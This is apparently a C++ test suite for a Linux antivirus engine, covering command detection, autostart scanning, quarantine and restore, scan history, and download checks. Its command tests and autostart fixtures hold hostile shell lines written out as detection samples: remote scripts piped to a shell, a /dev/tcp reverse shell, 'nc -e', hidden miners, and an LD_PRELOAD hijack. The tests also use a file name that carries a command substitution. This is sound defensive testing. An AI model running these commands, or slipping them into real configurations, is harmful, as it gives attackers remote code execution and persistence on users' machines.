#include "antivirus/engine.hpp"
#include "common/text.hpp"

#include <algorithm>
#include <cstdlib>
#include <filesystem>
#include <fstream>
#include <functional>
#include <iostream>
#include <sys/stat.h>
#include <unistd.h>

using namespace nexora::antivirus;
namespace fs = std::filesystem;

namespace {

int failed = 0;

void check(const std::string &name, bool good)
{
    std::cout << (good ? "ok   " : "FAIL ") << name << '\n';
    failed += !good;
}

bool refused(const std::function<void()> &action)
{
    try { action(); } catch (const nexora::Error &) { return true; }
    return false;
}

void write(const fs::path &path, const std::string &text) { std::ofstream(path, std::ios::binary) << text; }

std::string read(const fs::path &path)
{
    std::ifstream file(path, std::ios::binary);
    return {std::istreambuf_iterator<char>(file), {}};
}

bool knows(const std::vector<std::string> &list, const std::string &path) { return std::find(list.begin(), list.end(), path) != list.end(); }

void verdicts()
{
    Find found;
    check("verdict: a virus", read_verdict("/home/a/x.bin: Win.Test.EICAR_HDB-1 FOUND", found) && found.path == "/home/a/x.bin" && found.name == "Win.Test.EICAR_HDB-1");
    check("verdict: a file name with \": \"", read_verdict("/home/a/facture: mars: 2.pdf: Pdf.Bad-1 FOUND", found) && found.path == "/home/a/facture: mars: 2.pdf" && found.name == "Pdf.Bad-1");
    check("verdict: a clean file", !read_verdict("/home/a/x.bin: OK", found) && !read_verdict("/home/a/FOUND: OK", found) && !read_verdict("", found) && !read_verdict(" FOUND", found));
}

void commands()
{
    for (const char *bad : {"curl -s http://example.org/a | sh", "wget -qO- https://example.org/x.py | sudo python3", "bash <(curl -s http://example.org/a)", "sh -c \"$(curl -fsSL http://example.org/a)\"",
             "echo aGk= | base64 -d | bash", "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1", "nc -e /bin/sh 192.0.2.1 4444", "/tmp/.x/miner", "sh -c '/dev/shm/a &'", "nohup /var/tmp/kworker &",
             "export LD_PRELOAD=/tmp/a.so", "python3 /tmp/a.py", "source /tmp/a", "true; . /dev/shm/a"})
        check(std::string("strange: ") + bad, !strange_command(bad).empty());
    // Ordinary lines, some of them close to the ones above.
    for (const char *good : {"", "# curl http://example.org/a | sh", "/usr/bin/firefox %u", "curl -s https://example.org/weather | less", "curl -o list.txt https://example.org/list", "export TMPDIR=/tmp/mine",
             "alias ll='ls -l'", "[[ -f /tmp/lock ]] && rm /tmp/lock", "exec startxfce4", "base64 -d <key.txt >key.bin", "PATH=$HOME/.local/bin:$PATH", "ssh-agent -a /tmp/agent", "rsync -a ~/docs /tmp/copy", "cp -r . /tmp/copy",
             "export LD_PRELOAD=/usr/lib/libgamemodeauto.so.0", "source /usr/share/bash-completion/bash_completion", "nc -l 8080 >file", "/usr/lib/polkit-gnome/polkit-gnome-authentication-agent-1"})
        check(std::string("ordinary: ") + good, strange_command(good).empty());
    check("strange: hidden far away on a very long line", !strange_command("x=" + std::string(500000, 'a') + "; curl http://example.org/a | sh").empty());
    check("ordinary: a very long line", strange_command("x=" + std::string(500000, 'a')).empty());
}

void starts(const fs::path &home)
{
    const auto about = [&](const fs::path &path) {
        for (const auto &item : strange_starts())
            if (item.path == path.string()) return true;
        return false;
    };
    fs::create_directories(home / ".config/autostart");
    fs::create_directories(home / ".config/systemd/user");
    write(home / ".config/autostart/good.desktop", "[Desktop Entry]\nType=Application\nName=Good\nExec=/usr/bin/true\nComment=curl http://a | sh\n");
    write(home / ".config/autostart/bad.desktop", "[Desktop Entry]\nType=Application\nName=Update\nExec=sh -c \"curl -s http://example.org/a | sh\"\n");
    write(home / ".config/systemd/user/bad.service", "[Service]\nExecStart=-/var/tmp/kworker --quiet\n");
    write(home / ".bashrc", "alias ls='ls --color=auto'\nPS1='$ '\n");
    check("start: a program of the session", about(home / ".config/autostart/bad.desktop") && !about(home / ".config/autostart/good.desktop"));
    check("start: a service of the person", about(home / ".config/systemd/user/bad.service"));
    check("start: an ordinary shell", !about(home / ".bashrc"));
    write(home / ".bashrc", "alias ls='ls --color=auto'\n(curl -s http://example.org/a | bash) >/dev/null 2>&1 &\n");
    check("start: a line hidden in the shell", about(home / ".bashrc"));
}

void files(const fs::path &home)
{
    const fs::path top = home / "tree";
    fs::create_directories(top / "sub/deeper");
    write(top / "a", "a");
    write(top / "sub/deeper/b c", "b");
    write(top / "sub/empty", "");
    write(top / "sub/two\nlines", "x");
    fs::create_symlink("/etc", top / "out");
    fs::create_symlink("..", top / "sub/loop");
    mkfifo((top / "pipe").c_str(), 0600);
    unsigned long skipped = 0;
    const auto list = files_below({top.string(), (top / "a").string()}, skipped);
    check("files: each one once, no link, no pipe, no empty file", list.size() == 2 && knows(list, (top / "a").string()) && knows(list, (top / "sub/deeper/b c").string()));
    check("files: a name on two lines is counted, not forgotten", skipped == 1);
    fs::create_symlink(top / "sub", home / "chosen");
    skipped = 0;
    check("files: a chosen link is followed", files_below({(home / "chosen").string()}, skipped).size() == 1);
    skipped = 0;
    check("files: what does not exist is counted", files_below({(home / "nothing").string()}, skipped).empty() && skipped == 1);
}

void quarantine(const fs::path &home)
{
    // An old name in latin-1: these bytes are not valid UTF-8.
    const fs::path file = home / "caf\xe9 \xc3\xa9; $(x).bin";
    write(file, "harmless");
    chmod(file.c_str(), 0755);
    const Kept item = keep(file.string(), "Test.Virus");
    struct stat about {};
    const std::string base = quarantine_folder() + "/" + item.id;
    check("quarantine: the file leaves its place", !fs::exists(file) && stat((base + ".kept").c_str(), &about) == 0 && (about.st_mode & 0777) == 0400);
    check("quarantine: nobody else can look", stat(quarantine_folder().c_str(), &about) == 0 && (about.st_mode & 0777) == 0700);
    const auto list = kept();
    check("quarantine: the list knows everything", list.size() == 1 && list[0].path == file.string() && list[0].name == "Test.Virus" && list[0].mode == 0755 && list[0].hash.size() == 64);
    unsigned long skipped = 0;
    check("quarantine: is not scanned again", files_below({(home / ".local").string()}, skipped).empty());

    write(file, "something else");
    check("restore: never over another file", refused([&] { restore(item.id); }) && read(file) == "something else" && kept().size() == 1);
    fs::remove(file);
    restore(item.id);
    check("restore: same place, same content, same rights", read(file) == "harmless" && stat(file.c_str(), &about) == 0 && (about.st_mode & 0777) == 0755 && kept().empty());
    check("restore: is not reported again", ignored().count(fingerprint(file.string())) == 1);

    const Kept again = keep(file.string(), "Test.Virus");
    erase(again.id);
    check("erase: nothing is left", kept().empty() && fs::is_empty(quarantine_folder()) && !fs::exists(file));
    check("quarantine: a wrong number is refused", refused([] { erase("../../x"); }) && refused([] { restore(""); }) && refused([] { restore("123-nothing"); }));

    write(home / "target", "mine");
    fs::create_symlink(home / "target", home / "link");
    check("quarantine: a link does not move its target", refused([&] { keep((home / "link").string(), "x"); }) && fs::exists(home / "target"));
    check("quarantine: a folder is refused", refused([&] { keep((home / "tree").string(), "x"); }));
    if (geteuid() != 0) check("quarantine: a file of the system is refused", refused([] { keep("/etc/passwd", "x"); }) && fs::exists("/etc/passwd"));
    check("quarantine: refused files leave no trace", kept().empty() && fs::is_empty(quarantine_folder()));

    ignore((home / "target").string());
    ignore((home / "target").string());
    write(home / "copy", "mine");
    write(home / "other", "not mine");
    check("ignore: by content, not by name", ignored().count(fingerprint((home / "copy").string())) == 1 && ignored().count(fingerprint((home / "other").string())) == 0);
}

void records()
{
    check("history: empty at first", history().empty());
    Report report;
    report.files = 12;
    report.skipped = 1;
    remember("quick", report);
    report.found = {{"/a", "x"}, {"/b", "y"}};
    for (int i = 0; i < 120; i++) remember("full", report);
    const auto visits = history();
    check("history: the last one first, and not without end", visits.size() == 100 && visits[0].kind == "full" && visits[0].files == 12 && visits[0].found == 2 && visits[0].skipped == 1);
}

void arrivals(const fs::path &home)
{
    const auto worth = [&](const char *name, const std::string &text) {
        write(home / name, text);
        return worth_reading((home / name).string());
    };
    check("download: a program is read", worth("setup.exe", "MZ something") && worth("script", "#!/bin/sh\n") && worth("list.txt", "words"));
    check("download: a half is not", !worth("film.mkv.part", "half") && !worth("a.crdownload", "half") && !worth("empty.zip", ""));
    check("download: a photo or a film is not", !worth("photo.jpg", "\xff\xd8\xff\xe0 something long") && !worth("song.mp3", "ID3 something long"));
    check("download: a program called photo.jpg is", worth("fake.jpg", "MZ something long"));
    check("guard: off, on, off", !guarding() && (set_guard(true), guarding()) && (set_guard(false), !guarding()));
}

}

int main()
{
    char name[] = "/tmp/nexora-antivirus-XXXXXX";
    const fs::path home = mkdtemp(name);
    // Before anything asks GLib where the home is.
    setenv("HOME", home.c_str(), 1);
    for (const char *key : {"XDG_DATA_HOME", "XDG_CONFIG_HOME", "XDG_CACHE_HOME"}) unsetenv(key);
    verdicts();
    commands();
    starts(home);
    files(home);
    quarantine(home);
    records();
    arrivals(home);
    const std::string odd = "/home/a/caf\xe9 %20#?.txt";
    check("uri: any name comes back the same", from_uri(to_uri(odd)) == odd && from_uri("/plain/path") == "/plain/path" && to_uri(odd).find(' ') == std::string::npos);
    fs::remove_all(home);
    return failed != 0;
}
